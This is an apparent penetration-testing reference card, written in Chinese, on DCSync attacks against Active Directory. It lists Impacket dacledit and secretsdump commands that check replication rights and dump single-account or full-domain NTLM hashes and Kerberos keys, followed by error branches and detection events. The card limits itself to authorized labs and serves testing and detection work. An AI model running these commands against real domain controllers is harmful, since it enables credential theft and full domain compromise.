# DCSync 条件与命令（R-IDN-15）

- 服务：Active Directory 目录复制（DRSUAPI）权限核对与 DCSync 验证 ｜ 端口：445/tcp、135/tcp、389/tcp ｜ 动作：读取域对象复制权限、请求指定账户或全目录凭据数据、核对输出与失败原因 ｜ 工具：`impacket-dacledit`、`impacket-secretsdump` ｜ 适用系统与版本：Kali GNU/Linux Rolling（Impacket 0.13.1） ｜ 前提：仅限明确授权的 AD 靶场；账号被授予域对象的复制权限（如 Domain Admin、Enterprise Admin、域控账户或委派了复制权限的账号）；SMB/RPC 可达域控；输出含真实哈希，禁止写入报告或共享日志 ｜ 占位符：`<DC_IP>`、`<DOMAIN>`、`<DOMAIN_DN>`、`<USER>`、`<PASSWORD>`、`<NTHASH>`、`<TARGET_USER>`、`<OUTPUT_FILE>`、`<CCACHE_FILE>` ｜ 证据状态：文档核对

## 检查复制权限

`impacket-dacledit -action read -rights DCSync -principal '<TARGET_USER>' -target-dn '<DOMAIN_DN>' -dc-ip <DC_IP> <DOMAIN>/<USER>:<PASSWORD>`
条件：需要用当前授权账号读取域对象 DACL，确认 `<TARGET_USER>` 是否具备 DCSync 相关复制权限时使用。
作用：读取域对象 ACL 中与复制相关的 ACE；`-principal` 指定被检查的主体，`-target-dn` 指定域根 DN；普通账号通常没有读取 DACL 的权限，失败时应改用域管理员或带 `Get-Acl`/`dsacls` 的授权检查。

`impacket-dacledit -action read -rights DCSync -principal '<TARGET_USER>' -target-dn '<DOMAIN_DN>' -use-ldaps -dc-ip <DC_IP> <DOMAIN>/<USER>:<PASSWORD>`
条件：域控要求 LDAPS 或明文 LDAP 查询被拒绝时使用。
作用：通过 LDAPS 读取 DACL；若 TLS 证书校验失败，先确认目标证书信任链，不要在未授权情况下关闭校验。

## 请求凭据数据

`impacket-secretsdump <DOMAIN>/<USER>:<PASSWORD>@<DC_IP> -just-dc-user <TARGET_USER>`
条件：已确认授权测试账号具有复制权限，且只验证单个目标账户的 DCSync 能力时使用。
作用：通过 DRSUAPI 请求 `<TARGET_USER>` 的凭据数据；成功输出中会出现 NTLM 哈希或 Kerberos 密钥，应按敏感数据保护要求处理，失败时记录错误码而不记录凭据。

`impacket-secretsdump <DOMAIN>/<USER>:<PASSWORD>@<DC_IP> -just-dc -outputfile <OUTPUT_FILE>`
条件：授权靶场需要验证全目录同步影响、且已做好离线隔离存储时使用。
作用：通过 DRSUAPI 导出全目录哈希到 `<OUTPUT_FILE>` 相关文件；影响范围大且产生高敏感数据，生产中不得执行，除非有明确书面授权和容器化隔离。

`KRB5CCNAME=<CCACHE_FILE> impacket-secretsdump -k -no-pass <DOMAIN>/<USER>@<DC_IP> -just-dc-ntlm`
条件：已通过 Kerberos 获取有效 ccache（且 `KRB5CCNAME` 指向 `<CCACHE_FILE>`），希望避免命令行口令时使用。
作用：使用 Kerberos 票据请求 NTDS 哈希；若 ccache 过期、SPN 不匹配或时间偏差过大，会返回 Kerberos 认证错误。

`impacket-secretsdump -hashes :<NTHASH> <DOMAIN>/<USER>@<DC_IP> -just-dc-user <TARGET_USER>`
条件：已取得授权测试账号的 NTLM 哈希，且域控允许 NTLM 认证时使用。
作用：以哈希认证调用 DRSUAPI；`STATUS_LOGON_FAILURE` 常见于哈希格式错误、账号禁用或 NTLM 被限制。

## 预期输出与失败分支

- `rpc_s_access_denied`、`ERROR_DS_DRA_BAD_DN` 或 `Access denied`：账号缺少域对象复制权限、目标 DN 写错或 RPC 被防火墙拦截；需核对委派权限和端口。
- `KDC_ERR_...` 或 `KRB_AP_ERR_SKEW`：Kerberos 票据/时钟偏差/SPN 不匹配；校准时间或改用正确的 `-dc-ip`、域名称与 ccache。
- `[-] Could not connect`、`Connection refused` 或 timeout：域控 445/135 端口不可达或主机名为错误；检查网络 ACL 与目标地址。
- 输出中出现 `NTDS`、`SAM` 或哈希行不等于授权成功：只记录“是否可以在授权靶场读取”，不要复制凭据；非授权环境出现敏感输出应立即停止并销毁临时文件。
- 读取 DACL 时获 `Insufficient access`：当前账号无法读取安全描述符；这是权限结果，不能据此推断目标无 DCSync 权限。

## 对应检测观测

- 4662（目录服务访问，需配置 SACL）：重点检查复制权限 GUID，如 `1131f6aa-9c07-11d1-f79f-00c04fc2dcd2`（DS-Replication-Get-Changes）、`1131f6ab-...`（Get-Changes-All）、`89e95b76-...`（Get-Changes-In-Filtered-Set）。
- 4624/4625：来自非域控主机、非预期账号的登录；DCSync 常伴随 4624 LogonType 3 或 Kerberos 认证与域控网络会话。
- 域控日志：DRSUAPI 请求、Directory Service 诊断日志异常、非域控来源的复制活动；SEIM/NDR 可检测 DRSUAPI 流量与异常 SMB/RPC 访问。
- 终端/命令行：`secretsdump`、`dacledit` 进程与临时输出文件；凭据导出常伴随大文件写入或外传尝试。

## 来源与许可

- Impacket 0.13.1 `secretsdump.py -h`、`dacledit.py -h` 输出与 DCSync 公开研究（DRSUAPI 复制权限）；Microsoft Learn 的目录复制权限 GUID 与 4662 审计说明；Impacket 许可按上游仓库。本文仅限授权测试。
